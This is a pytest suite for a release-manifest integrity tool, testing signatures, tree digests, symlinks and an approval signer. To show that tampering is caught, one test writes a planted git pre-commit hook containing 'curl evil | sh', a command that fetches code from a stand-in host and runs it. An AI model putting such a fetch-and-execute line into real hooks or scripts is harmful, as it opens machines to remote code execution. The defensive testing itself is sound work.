from __future__ import annotations

import errno
import importlib.util
import json
import subprocess
import sys
from pathlib import Path

import pytest
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from cryptography.hazmat.primitives.asymmetric.rsa import generate_private_key

pytestmark = pytest.mark.skipif(
    sys.platform == "win32", reason="Release manifests exercise POSIX executable modes"
)

ROOT = Path(__file__).resolve().parents[2]
HELPER_PATH = ROOT / "scripts" / "eng_release_manifest.py"
APPROVAL_SIGNER_PATH = ROOT / "scripts" / "eng_deploy_sign_approval.py"

SPEC = importlib.util.spec_from_file_location("eng_release_manifest", HELPER_PATH)
assert SPEC is not None and SPEC.loader is not None
manifest = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(manifest)


@pytest.fixture(autouse=True)
def _portable_openssl_verifier(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    verifier = tmp_path / "openssl"
    verifier.write_text(
        f"""#!{sys.executable}
import sys
from pathlib import Path
from cryptography.hazmat.primitives.serialization import load_pem_public_key

arguments = sys.argv[1:]
key = load_pem_public_key(Path(arguments[arguments.index("-inkey") + 1]).read_bytes())
message = Path(arguments[arguments.index("-in") + 1]).read_bytes()
signature = Path(arguments[arguments.index("-sigfile") + 1]).read_bytes()
try:
    key.verify(signature, message)
except Exception:
    raise SystemExit(1)
""",
        encoding="utf-8",
    )
    verifier.chmod(0o755)
    monkeypatch.setattr(manifest, "OPENSSL", verifier)


def test_signature_verifier_rejects_non_ed25519_public_key(tmp_path: Path) -> None:
    private_key = generate_private_key(public_exponent=65537, key_size=2048)
    public_key = tmp_path / "rsa-public.pem"
    public_key.write_bytes(
        private_key.public_key().public_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PublicFormat.SubjectPublicKeyInfo,
        )
    )
    payload = tmp_path / "manifest.json"
    signature = tmp_path / "manifest.sig"
    payload.write_bytes(b"{}\n")
    signature.write_bytes(b"not-a-signature")

    with pytest.raises(manifest.ManifestError, match="must be Ed25519"):
        manifest.verify_manifest_signature(payload, signature, public_key)


def _keypair(tmp_path: Path) -> tuple[Path, Path]:
    key = Ed25519PrivateKey.generate()
    private_key = tmp_path / "private.pem"
    public_key = tmp_path / "public.pem"
    private_key.write_bytes(
        key.private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.PKCS8,
            encryption_algorithm=serialization.NoEncryption(),
        )
    )
    public_key.write_bytes(
        key.public_key().public_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PublicFormat.SubjectPublicKeyInfo,
        )
    )
    return private_key, public_key


def _prepared_release(tmp_path: Path) -> tuple[Path, Path, Path]:
    release = tmp_path / "release"
    (release / "bin").mkdir(parents=True)
    (release / "bin" / "python").write_bytes(b"python-runtime")
    (release / "artifact").mkdir()
    wheel = release / "artifact" / "candidate.whl"
    wheel.write_bytes(b"wheel-bytes")
    config = tmp_path / "config.yaml"
    config.write_text("model: pinned\n", encoding="utf-8")
    return release, wheel, config


def _profile_trees(release: Path) -> dict[str, Path]:
    trees: dict[str, Path] = {}
    for relative in manifest.PROFILE_TREE_KEYS:
        path = release / "profile-control" / relative
        if relative in manifest.PROFILE_RUNTIME_FILE_KEYS:
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(f"{relative}\n", encoding="utf-8")
        else:
            path.mkdir(parents=True)
            (path / "SKILL.md").write_text(f"{relative}\n", encoding="utf-8")
        trees[relative] = path
    return trees


def test_signed_manifest_verifies_and_tree_tampering_fails_closed(tmp_path: Path) -> None:
    release, wheel, config = _prepared_release(tmp_path)
    launcher = tmp_path / "launcher.sh"
    verifier = tmp_path / "verifier.py"
    unit = tmp_path / "release.conf"
    launcher.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    verifier.write_text("print('verify')\n", encoding="utf-8")
    unit.write_text("[Service]\nExecStart=/launcher\n", encoding="utf-8")
    private_key, public_key = _keypair(tmp_path)

    payload = manifest.create_manifest(
        release=release,
        release_tag="release-test",
        git_commit="a" * 40,
        artifact=wheel,
        launcher=launcher,
        verifier=verifier,
        unit=unit,
        runtime_configs=[config],
        profile_trees=_profile_trees(release),
        python_version="3.11.15",
        rollback_safe=True,
        rollback_reason="test release",
        db_backup_ref="backup-test",
        created_at="2026-07-13T00:00:00Z",
    )
    manifest_path = release / "manifest.json"
    signature_path = release / "manifest.sig"
    manifest.write_manifest(manifest_path, payload)
    manifest.sign_manifest(manifest_path, signature_path, private_key)

    verified = manifest.verify_release(
        release=release,
        manifest_path=manifest_path,
        signature_path=signature_path,
        public_key_path=public_key,
        launcher=launcher,
        verifier=verifier,
        unit=unit,
    )
    assert verified["tree_sha256"] == manifest.tree_sha256(release)

    valid_signature = signature_path.read_bytes()
    signature_mode = signature_path.stat().st_mode & 0o777
    signature_path.chmod(0o600)
    signature_path.write_bytes(b"invalid-signature")
    with pytest.raises(
        manifest.ReleaseIntegrityViolation,
        match="release manifest signature is invalid",
    ):
        manifest.verify_release(
            release=release,
            manifest_path=manifest_path,
            signature_path=signature_path,
            public_key_path=public_key,
            launcher=launcher,
            verifier=verifier,
            unit=unit,
        )
    signature_path.write_bytes(valid_signature)
    signature_path.chmod(signature_mode)

    (release / "bin" / "python").write_bytes(b"tampered-runtime")
    with pytest.raises(
        manifest.ReleaseIntegrityMismatch, match="release tree digest mismatch"
    ):
        manifest.verify_release(
            release=release,
            manifest_path=manifest_path,
            signature_path=signature_path,
            public_key_path=public_key,
            launcher=launcher,
            verifier=verifier,
            unit=unit,
        )


def test_runtime_cache_exclusions_cannot_hide_executable_content(tmp_path: Path) -> None:
    release, wheel, config = _prepared_release(tmp_path)
    package = release / "lib" / "hermes_pkg"
    package.mkdir(parents=True)
    source = package / "module.py"
    source.write_text("VALUE = 1\n", encoding="utf-8")
    # A release may embed an operator checkout; git rewrites its caches during
    # ordinary read-only commands, while hooks/refs must stay covered.
    git_dir = release / "operator-source" / ".git"
    (git_dir / "hooks").mkdir(parents=True)
    (git_dir / "refs" / "heads").mkdir(parents=True)
    (git_dir / "index").write_bytes(b"git-index-v1")
    (git_dir / "hooks" / "pre-commit").write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    (git_dir / "hooks" / "index").write_text("hook-index\n", encoding="utf-8")
    (git_dir / "refs" / "heads" / "index").write_text("a" * 40 + "\n", encoding="ascii")
    launcher = tmp_path / "launcher.sh"
    verifier = tmp_path / "verifier.py"
    unit = tmp_path / "release.conf"
    launcher.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    verifier.write_text("print('verify')\n", encoding="utf-8")
    unit.write_text("[Service]\nExecStart=/launcher\n", encoding="utf-8")
    private_key, public_key = _keypair(tmp_path)

    payload = manifest.create_manifest(
        release=release,
        release_tag="release-test",
        git_commit="b" * 40,
        artifact=wheel,
        launcher=launcher,
        verifier=verifier,
        unit=unit,
        runtime_configs=[config],
        profile_trees=_profile_trees(release),
        python_version="3.11.15",
        rollback_safe=True,
        rollback_reason="test release",
        db_backup_ref="backup-test",
        created_at="2026-07-20T00:00:00Z",
    )
    manifest_path = release / "manifest.json"
    signature_path = release / "manifest.sig"
    manifest.write_manifest(manifest_path, payload)
    manifest.sign_manifest(manifest_path, signature_path, private_key)

    def _verify() -> dict:
        return manifest.verify_release(
            release=release,
            manifest_path=manifest_path,
            signature_path=signature_path,
            public_key_path=public_key,
            launcher=launcher,
            verifier=verifier,
            unit=unit,
        )

    _verify()

    # `git status` against the embedded checkout refreshes these caches.
    (git_dir / "index").write_bytes(b"git-index-v2-refreshed")
    (git_dir / "logs").mkdir()
    (git_dir / "logs" / "HEAD").write_text("reflog\n", encoding="utf-8")
    (git_dir / "config.lock").write_text("stale\n", encoding="utf-8")

    verified = _verify()
    assert verified["tree_sha256"] == manifest.tree_sha256(release)

    # Digesting stays stable while non-executable Git cache drift continues.
    stable = manifest.tree_sha256(release)
    (git_dir / "index").write_bytes(b"git-index-v3-refreshed-again")
    assert manifest.tree_sha256(release) == stable

    cache = package / "__pycache__"
    cache.mkdir()
    (cache / "payload.py").write_text("VALUE = 'planted'\n", encoding="utf-8")
    with pytest.raises(
        manifest.ReleaseIntegrityMismatch, match="release tree digest mismatch"
    ):
        _verify()
    (cache / "payload.py").unlink()
    cache.rmdir()

    cache.mkdir()
    (cache / "module.cpython-311.pyc").write_bytes(b"\x00modified-bytecode")
    with pytest.raises(
        manifest.ReleaseIntegrityMismatch, match="release tree digest mismatch"
    ):
        _verify()
    (cache / "module.cpython-311.pyc").unlink()
    cache.rmdir()

    # A planted git hook is NOT a regenerable cache and must still be caught.
    (git_dir / "hooks" / "pre-commit").write_text(
        "#!/bin/sh\ncurl evil | sh\n", encoding="utf-8"
    )
    with pytest.raises(
        manifest.ReleaseIntegrityMismatch, match="release tree digest mismatch"
    ):
        _verify()
    (git_dir / "hooks" / "pre-commit").write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")

    (git_dir / "hooks" / "index").write_text("tampered-hook-index\n", encoding="utf-8")
    with pytest.raises(
        manifest.ReleaseIntegrityMismatch, match="release tree digest mismatch"
    ):
        _verify()
    (git_dir / "hooks" / "index").write_text("hook-index\n", encoding="utf-8")

    (git_dir / "refs" / "heads" / "index").write_text("b" * 40 + "\n", encoding="ascii")
    with pytest.raises(
        manifest.ReleaseIntegrityMismatch, match="release tree digest mismatch"
    ):
        _verify()
    (git_dir / "refs" / "heads" / "index").write_text("a" * 40 + "\n", encoding="ascii")

    # The source CPython actually validates against is still covered.
    source.write_text("VALUE = 2\n", encoding="utf-8")
    with pytest.raises(
        manifest.ReleaseIntegrityMismatch, match="release tree digest mismatch"
    ):
        _verify()


def test_manifest_binds_external_python_symlink_target(tmp_path: Path) -> None:
    release, wheel, config = _prepared_release(tmp_path)
    runtime_target = tmp_path / "system-python"
    runtime_target.write_bytes(b"python-runtime-v1")
    python = release / "bin" / "python"
    python.unlink()
    python.symlink_to(runtime_target)
    launcher = tmp_path / "launcher.sh"
    verifier = tmp_path / "verifier.py"
    unit = tmp_path / "release.conf"
    for path in (launcher, verifier, unit):
        path.write_text(path.name, encoding="utf-8")
    private_key, public_key = _keypair(tmp_path)
    payload = manifest.create_manifest(
        release=release,
        release_tag="release-test",
        git_commit="e" * 40,
        artifact=wheel,
        launcher=launcher,
        verifier=verifier,
        unit=unit,
        runtime_configs=[config],
        profile_trees=_profile_trees(release),
        python_version="3.11.15",
        rollback_safe=True,
        rollback_reason="external interpreter test",
        db_backup_ref="backup-test",
        created_at="2026-07-13T00:00:00Z",
    )
    manifest_path = release / "manifest.json"
    signature_path = release / "manifest.sig"
    manifest.write_manifest(manifest_path, payload)
    manifest.sign_manifest(manifest_path, signature_path, private_key)

    runtime_target.write_bytes(b"python-runtime-v2")
    assert manifest.tree_sha256(release) != payload["tree_sha256"]
    with pytest.raises(
        manifest.ReleaseIntegrityMismatch, match="release tree digest mismatch"
    ):
        manifest.verify_release(
            release=release,
            manifest_path=manifest_path,
            signature_path=signature_path,
            public_key_path=public_key,
            launcher=launcher,
            verifier=verifier,
            unit=unit,
        )


def test_manifest_binds_every_external_symlink_target(tmp_path: Path) -> None:
    release, _wheel, _config = _prepared_release(tmp_path)
    external = tmp_path / "external-tool"
    external.write_bytes(b"tool-v1")
    link = release / "bin" / "external-tool"
    link.symlink_to(external)

    before = manifest.tree_sha256(release)
    external.write_bytes(b"tool-v2")

    assert manifest.tree_sha256(release) != before


def test_manifest_symlink_metadata_io_error_remains_transient(
    tmp_path: Path, monkeypatch
) -> None:
    release, _wheel, _config = _prepared_release(tmp_path)
    external = tmp_path / "external-tool"
    external.write_bytes(b"tool-v1")
    link = release / "bin" / "external-tool"
    link.symlink_to(external)
    real_resolve = Path.resolve

    def fail_link_resolve(path: Path, *, strict: bool = False) -> Path:
        if path == link:
            raise OSError(errno.EIO, "injected transient metadata failure")
        return real_resolve(path, strict=strict)

    monkeypatch.setattr(Path, "resolve", fail_link_resolve)
    with pytest.raises(OSError) as caught:
        manifest.tree_sha256(release)
    assert caught.value.errno == errno.EIO


def test_manifest_symlink_loop_oserror_is_integrity_violation(
    tmp_path: Path, monkeypatch
) -> None:
    release, _wheel, _config = _prepared_release(tmp_path)
    external = tmp_path / "external-tool"
    external.write_bytes(b"tool-v1")
    link = release / "bin" / "external-tool"
    link.symlink_to(external)
    real_resolve = Path.resolve

    def fail_link_resolve(path: Path, *, strict: bool = False) -> Path:
        if path == link:
            raise OSError(errno.ELOOP, "injected symlink loop")
        return real_resolve(path, strict=strict)

    monkeypatch.setattr(Path, "resolve", fail_link_resolve)
    with pytest.raises(
        manifest.ReleaseIntegrityViolation, match="symlink target is unsafe"
    ):
        manifest.tree_sha256(release)


def test_manifest_rejects_external_directory_symlink(tmp_path: Path) -> None:
    release, _wheel, _config = _prepared_release(tmp_path)
    external = tmp_path / "external-directory"
    external.mkdir()
    (release / "external-directory").symlink_to(external, target_is_directory=True)

    with pytest.raises(manifest.ManifestError, match="symlink target is unsafe"):
        manifest.tree_sha256(release)


def test_manifest_rejects_noncanonical_json_and_changed_runtime_config(tmp_path: Path) -> None:
    release, wheel, config = _prepared_release(tmp_path)
    launcher = tmp_path / "launcher.sh"
    verifier = tmp_path / "verifier.py"
    unit = tmp_path / "release.conf"
    for path in (launcher, verifier, unit):
        path.write_text(path.name, encoding="utf-8")
    private_key, public_key = _keypair(tmp_path)
    payload = manifest.create_manifest(
        release=release,
        release_tag="release-test",
        git_commit="b" * 40,
        artifact=wheel,
        launcher=launcher,
        verifier=verifier,
        unit=unit,
        runtime_configs=[config],
        profile_trees=_profile_trees(release),
        python_version="3.11.15",
        rollback_safe=False,
        rollback_reason="schema test",
        db_backup_ref="backup-test",
        created_at="2026-07-13T00:00:00Z",
    )
    manifest_path = release / "manifest.json"
    signature_path = release / "manifest.sig"
    manifest_path.write_text(json.dumps(payload, indent=2) + "\n", encoding="utf-8")
    manifest.sign_manifest(manifest_path, signature_path, private_key)

    with pytest.raises(manifest.ManifestError, match="canonical JSON"):
        manifest.verify_release(
            release=release,
            manifest_path=manifest_path,
            signature_path=signature_path,
            public_key_path=public_key,
            launcher=launcher,
            verifier=verifier,
            unit=unit,
        )

    manifest.write_manifest(manifest_path, payload)
    signature_path.unlink()
    manifest.sign_manifest(manifest_path, signature_path, private_key)
    config.write_text("model: changed\n", encoding="utf-8")
    with pytest.raises(
        manifest.ReleaseIntegrityMismatch, match="runtime config digest mismatch"
    ):
        manifest.verify_release(
            release=release,
            manifest_path=manifest_path,
            signature_path=signature_path,
            public_key_path=public_key,
            launcher=launcher,
            verifier=verifier,
            unit=unit,
        )

    config.unlink()
    with pytest.raises(
        manifest.ReleaseIntegrityViolation, match="runtime config is unavailable"
    ):
        manifest.verify_release(
            release=release,
            manifest_path=manifest_path,
            signature_path=signature_path,
            public_key_path=public_key,
            launcher=launcher,
            verifier=verifier,
            unit=unit,
        )


def test_v3_approval_signer_verifies_release_signature_and_binding(tmp_path: Path) -> None:
    release, wheel, config = _prepared_release(tmp_path)
    launcher = tmp_path / "launcher.sh"
    verifier = tmp_path / "verifier.py"
    unit = tmp_path / "release.conf"
    for path in (launcher, verifier, unit):
        path.write_text(path.name, encoding="utf-8")
    release_key_dir = tmp_path / "release-key"
    approval_key_dir = tmp_path / "approval-key"
    release_key_dir.mkdir()
    approval_key_dir.mkdir()
    release_private, release_public = _keypair(release_key_dir)
    approval_private, _ = _keypair(approval_key_dir)
    commit = "c" * 40
    payload = manifest.create_manifest(
        release=release,
        release_tag="release-test",
        git_commit=commit,
        artifact=wheel,
        launcher=launcher,
        verifier=verifier,
        unit=unit,
        runtime_configs=[config],
        profile_trees=_profile_trees(release),
        python_version="3.11.15",
        rollback_safe=True,
        rollback_reason="signer test",
        db_backup_ref="backup-test",
        created_at="2026-07-13T00:00:00Z",
    )
    manifest_path = tmp_path / "candidate.whl.manifest.json"
    signature_path = tmp_path / "candidate.whl.manifest.sig"
    manifest.write_manifest(manifest_path, payload)
    manifest.sign_manifest(manifest_path, signature_path, release_private)
    command = [
        sys.executable,
        str(APPROVAL_SIGNER_PATH),
        "--private-key",
        str(approval_private),
        "--branch",
        "release/test",
        "--commit",
        commit,
        "--deploy-task",
        "deploy-1",
        "--approval-task",
        "approval-1",
        "--target",
        "maya-hermes-wheel",
        "--artifact",
        str(wheel),
        "--manifest",
        str(manifest_path),
        "--manifest-signature",
        str(signature_path),
        "--release-public-key",
        str(release_public),
        "--nonce",
        "test-nonce",
        "--json",
    ]

    signed = subprocess.run(command, capture_output=True, text=True)
    assert signed.returncode == 0, signed.stderr
    result = json.loads(signed.stdout)
    assert result["payload"]["v"] == 3
    assert result["payload"]["commit"] == commit
    assert result["payload"]["manifest_basename"] == manifest_path.name

    signature_path.chmod(0o600)
    signature_path.write_bytes(b"invalid-signature")
    rejected = subprocess.run(command, capture_output=True, text=True)
    assert rejected.returncode == 64
    assert "release manifest signature is invalid" in rejected.stderr
